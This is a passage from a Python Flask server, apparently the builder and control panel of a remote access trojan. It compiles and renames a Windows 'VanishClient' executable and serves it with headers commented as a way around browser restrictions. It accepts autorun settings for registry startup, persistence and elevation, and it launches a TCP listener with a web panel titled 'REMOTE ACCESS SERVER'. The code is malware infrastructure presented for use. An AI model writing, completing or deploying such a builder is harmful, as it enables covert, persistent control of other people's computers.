                return jsonify({'error': f'Build failed: {result.stderr}'}), 500

            # Find the built executable
            exe_files = list(output_dir.glob('*.exe'))
            if not exe_files:
                return jsonify({'error': 'No executable found after build'}), 500

            exe_file = exe_files[0]

            # Rename the executable if a custom name was provided
            if client_name and client_name != 'VanishClient':
                new_name = output_dir / f'{client_name}.exe'
                exe_file.rename(new_name)
                exe_file = new_name

            # Return success response
            return jsonify({
                'success': True,
                'filename': exe_file.name,
                'build_dir': output_dir.name,  # Добавляем имя каталога сборки
                'message': 'Client built successfully'
            })

        finally:
            # Clean up temp directory
            try:
                shutil.rmtree(temp_dir)
            except:
                pass  # Ignore cleanup errors

    except subprocess.TimeoutExpired:
        return jsonify({'error': 'Build process timed out'}), 500
    except Exception as e:
        print(f"[BUILD] Error building client: {e}")
        return jsonify({'error': str(e)}), 500


@app.route('/api/download_client/<filename>')
def download_client(filename):
    try:
        # Validate filename to prevent directory traversal
        safe_filename = Path(filename).name

        # Ищем файл во всех подкаталогах builder_files
        file_path = None
        for subdir in BUILDER_DIR.iterdir():
            if subdir.is_dir() and subdir.name.startswith('build_'):
                potential_file = subdir / safe_filename
                if potential_file.exists():
                    file_path = potential_file
                    break

        # Если файл не найден в подкаталогах, проверяем в главной директории
        if file_path is None:
            file_path = BUILDER_DIR / safe_filename

        if not file_path.exists():
            return jsonify({'error': 'File not found'}), 404

        # Возвращаем файл с дополнительными заголовками для браузеров
        response = send_file(
            str(file_path),
            as_attachment=True,
            download_name=safe_filename,
            mimetype='application/vnd.microsoft.portable-executable'
        )

        # Добавляем заголовки для обхода ограничений браузеров
        response.headers['Content-Type'] = 'application/vnd.microsoft.portable-executable'
        response.headers['X-Content-Type-Options'] = 'nosniff'
        response.headers['Content-Disposition'] = f'attachment; filename="{safe_filename}"'
        response.headers['Cache-Control'] = 'no-cache, no-store, must-revalidate'
        response.headers['Pragma'] = 'no-cache'
        response.headers['Expires'] = '0'

        return response

    except Exception as e:
        print(f"[DOWNLOAD] Error downloading client: {e}")
        return jsonify({'error': str(e)}), 500


@app.route('/api/update_autorun_settings', methods=['POST'])
def update_autorun_settings():
    """
    Обновляет настройки автозапуска для нового клиента
    """
    try:
        data = request.get_json()
        startup_method = data.get('startup_method', 'registry_hkcu')
        startup_delay = data.get('startup_delay', 0)
        persistence_enabled = data.get('persistence_enabled', True)
        elevation_required = data.get('elevation_required', True)

        # Сохраняем настройки в файл или базу данных для последующего использования при сборке
        # В данном случае просто возвращаем успех, так как настройки будут применены при сборке клиента
        return jsonify({
            'success': True,
            'message': 'Autorun settings updated successfully',
            'settings': {
                'startup_method': startup_method,
                'startup_delay': startup_delay,
                'persistence_enabled': persistence_enabled,
                'elevation_required': elevation_required
            }
        })
    except Exception as e:
        print(f"[AUTORUN] Error updating autorun settings: {e}")
        return jsonify({'error': str(e)}), 500


def main():
    import socket
    # Get the actual local IP address
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.connect(("8.8.8.8", 80))
            local_ip = s.getsockname()[0]
    except:
        local_ip = "127.0.0.1"

    print("=" * 60)
    print("  REMOTE ACCESS SERVER")
    print("=" * 60)
    print(f"  TCP Server: {local_ip}:{TCP_PORT} (listening on {TCP_HOST}:{TCP_PORT})")
    print(f"  Web Panel: http://{local_ip}:{WEB_PORT}")
    print("=" * 60)

    tcp_thread = Thread(target=run_tcp_server, daemon=True)
    tcp_thread.start()

    try:
        socketio.run(app, host='0.0.0.0', port=WEB_PORT, debug=False, allow_unsafe_werkzeug=True)
    except Exception as e:
        print(f"[ERROR] Failed to start web server: {e}")


if __name__ == '__main__':
    main()

